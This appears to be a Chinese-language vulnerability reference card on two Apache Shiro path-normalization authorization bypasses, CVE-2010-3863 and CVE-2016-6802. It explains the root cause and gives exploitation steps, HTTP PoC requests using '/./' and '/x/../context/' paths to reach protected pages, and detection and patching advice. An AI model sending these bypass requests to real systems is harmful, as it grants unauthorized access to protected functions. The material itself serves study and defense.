---
id: web-java-framework-shiro-uri-contextpath-normalization-auth-bypass
title: Shiro 请求 URI/ContextPath 未标准化鉴权绕过：/./ 与 /x/../context 穿越（CVE-2010-3863、CVE-2016-6802）
type: scenario
domain: web
path: web/java/framework/shiro
technique: shiro-uri-contextpath-normalization-bypass
aliases:
- CVE-2010-3863
- CVE-2016-6802
- Shiro 路径标准化绕过
- Shiro /./ 绕过
- ContextPath 穿越绕过
- remoting.jsp 权限绕过
tags:
- java
- shiro
- auth-bypass
- path-normalization
- context-path
- access-control
- cve
cve:
- CVE-2010-3863
- CVE-2016-6802
affected_versions: 'CVE-2010-3863: Shiro < 1.1.0 与 JSecurity 0.9.x；CVE-2016-6802: Shiro < 1.3.2（原文明确）'
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V810
  verified_at: '2026-11-15T09:52:04+08:00'
  notes: '已对照原文全文与 61 张本地图核对：版本与原文表格/章节一致（CVE-2010-3863: Shiro<1.1.0 与 JSecurity 0.9.x；CVE-2016-6802: Shiro<1.3.2），affected_versions 已按原文设置。图 3 显示 /samples_web_war/./remoting.jsp 200 Remoting；图 21/22 显示 /altEr/../samples_web_war/remoting.jsp 200 且 contextPath=/altEr/../samples_web_war、requestUri=/samples_web_war/remoting.jsp、startsWithIgnoreCase 失败返回完整 requestUri，与卡片机理一致。dedup 候选 spring-path-auth-bypass 覆盖 1957/11989/13933/17523，非同一 CVE 链。PoC 未复跑。'
---

## 一句话结论

Shiro 早期版本在计算「应用内路径」时，对 `request.getRequestURI()` 只做 URL 解码与去分号、对 `getContextPath()` 只做解码，都不做 `.`/`..` 路径标准化：攻击者用 `/./remoting.jsp` 或 `/alter/../<context>/remoting.jsp` 让 Shiro 的 Ant 匹配落空、命中兜底 `/** = anon`，而容器/Spring 仍规范化到受保护资源，从而未授权访问（CVE-2010-3863、CVE-2016-6802）。

## 原理

- **Shiro 的鉴权路径来源**：`PathMatchingFilterChainResolver#getChain` → `WebUtils.getPathWithinApplication(request)`：
  ```java
  String contextPath = getContextPath(request);
  String requestUri = getRequestUri(request);
  String path = getRemainingPath(requestUri, contextPath, true);
  return path != null ? (hasText(path) ? path : "/") : requestUri;
  ```
  `getRequestUri` 内部是 `normalize(decodeAndCleanUriString(request, uri))`（旧版没有 `normalize`），`decodeAndCleanUriString` 只做 URL 解码并在第一个 `;` 处截断；`getContextPath` 只做 `decodeRequestString`。
- **CVE-2010-3863——requestURI 未标准化**：`/./remoting.jsp` 不会被标准化成 `/remoting.jsp`，因此既不匹配精确规则 `/remoting.jsp = authc`，也不匹配 `/account/**`，最终落到兜底的 `/** = anon` 被放行；Web 容器把 `/./remoting.jsp` 正常解析为 `remoting.jsp` 返回受保护内容。
- **CVE-2016-6802——ContextPath 未标准化**：容器/请求中的 context path 可被构造成 `/altEr/../samples_web_war` 这类含 `..` 的形式。`getRemainingPath` 用 `StringUtils.startsWithIgnoreCase(requestUri, contextPath)` 判断前缀；由于 requestUri 是 `/samples_web_war/remoting.jsp`，而 contextPath 是 `/altEr/../samples_web_war`，前缀判断失败，函数直接返回完整 requestUri（`/samples_web_war/remoting.jsp`）。Shiro 用这个带 context 前缀的路径去匹配应用内规则全部失败，落到 `/** = anon`；Spring 则把 `/alter/../samples_web_war/remoting.jsp` 标准化回应用内路径并路由到受保护的 JSP。
- **为什么成立**：鉴权组件把「未经标准化的请求路径」当作匹配依据，而真正处理请求的容器/框架会做路径规范化；同一请求在两侧得到不同路径，鉴权规则被绕过。根因是缺少统一的路径标准化，而不是某一条规则写错。

## 触发条件

- Shiro 版本落在 CVE-2010-3863（< 1.1.0 / JSecurity 0.9.x）或 CVE-2016-6802（< 1.3.2）范围内。
- 应用用 Shiro 的 path-based filter chain 做鉴权，并且存在兜底放行规则（如 `/** = anon`）与需要保护的精确路径（如 `/remoting.jsp = authc`）。
- 受保护资源可通过附加 `.`/`..` 段的路径被容器路由到（Tomcat 会规范化；context 名大小写/前缀可构造）。
- 应用没有在 Shiro 之外再做一层独立的路径白名单/鉴权。

## 利用步骤

1. 确认目标使用 Shiro（`rememberMe=deleteMe`、登录跳转、Shiro 错误页），并确定应用 context path（如 `/samples_web_war`）。
2. 未登录直接访问受保护路径（如 `/remoting.jsp`），确认会被重定向到登录页。
3. CVE-2010-3863：在路径前插入 `/./`，请求 `/./remoting.jsp`（或 `/.//remoting.jsp`），观察是否直接返回受保护内容。
4. CVE-2016-6802：构造带 `..` 的 context 前缀，请求 `/<任意路径>/../<context>/remoting.jsp`（如 `/alter/../samples_web_war/remoting.jsp`），使 Shiro 前缀判断失败并落到 `/**` 放行。
5. 成功后以未授权身份访问管理/敏感功能；可结合其他 Shiro 漏洞扩大影响。

## PoC

```http
# CVE-2010-3863：requestURI 缺少标准化
GET /./remoting.jsp HTTP/1.1
Host: target:8080

# CVE-2016-6802：ContextPath 缺少标准化
GET /alter/../samples_web_war/remoting.jsp HTTP/1.1
Host: target:8080
Cookie: JSESSIONID=<session>
```

Shiro 配置示例（文章）：

```ini
[urls]
/login.jsp = authc
/logout = logout
/account/** = authc
/remoting.jsp = authc, perms["audit:list"]
/** = anon
```

结果：`/./remoting.jsp` 与 `/alter/../samples_web_war/remoting.jsp` 均 200 返回 `Remoting` 页面，而直接访问 `/remoting.jsp` 跳转登录。

## 变体与关联

- 变体：`..` 的层级数量、context 名大小写、多余的 `//` 与混合编码都可让 Shiro 的前缀/精确匹配与实际路由不一致；本质是任何容器会规范化而 Shiro 不会规范化的路径段。
- 关联：[[web-java-framework-shiro-spring-path-auth-bypass]] 是 Shiro 与 Spring 对 `;`、双重编码与空白 trim 的处理差异（CVE-2020-1957/11989/13933/17523）；本卡是更早的「Shiro 单侧未标准化」问题，两者常在同一目标上按版本组合尝试。
- 关联：[[web-java-framework-shiro-550-hardcoded-key-deserialization]]（鉴权绕过可扩大 rememberMe 反序列化入口）。
- 边界：新版本 Shiro 在 `getRequestUri`/`getContextPath` 中加入了 `normalize`，上述路径会被规范化而失效；若容器本身拒绝 `.`/`..` 段（或 WAF 拦截），攻击也不成立。

## 检测与防御

- 修复：升级 Shiro 至 1.1.0（CVE-2010-3863）、1.3.2（CVE-2016-6802）或更高；修复方式是在 `getRequestUri`/`getContextPath` 返回前调用路径标准化 `normalize`。
- 防御：鉴权与路由使用同一套规范化后的路径；对 `..`、`.`、`//`、`;`、编码字符做拒绝或归一化；不要依赖 `/** = anon` 这种兜底放行，改为默认拒绝 + 显式白名单。
- 检测：访问日志出现 `/./`、`/../`、`/x/../context/` 等路径变体且返回 200；Shiro 放行但容器路由到受保护资源的日志差异；WAF 对路径穿越模式告警。
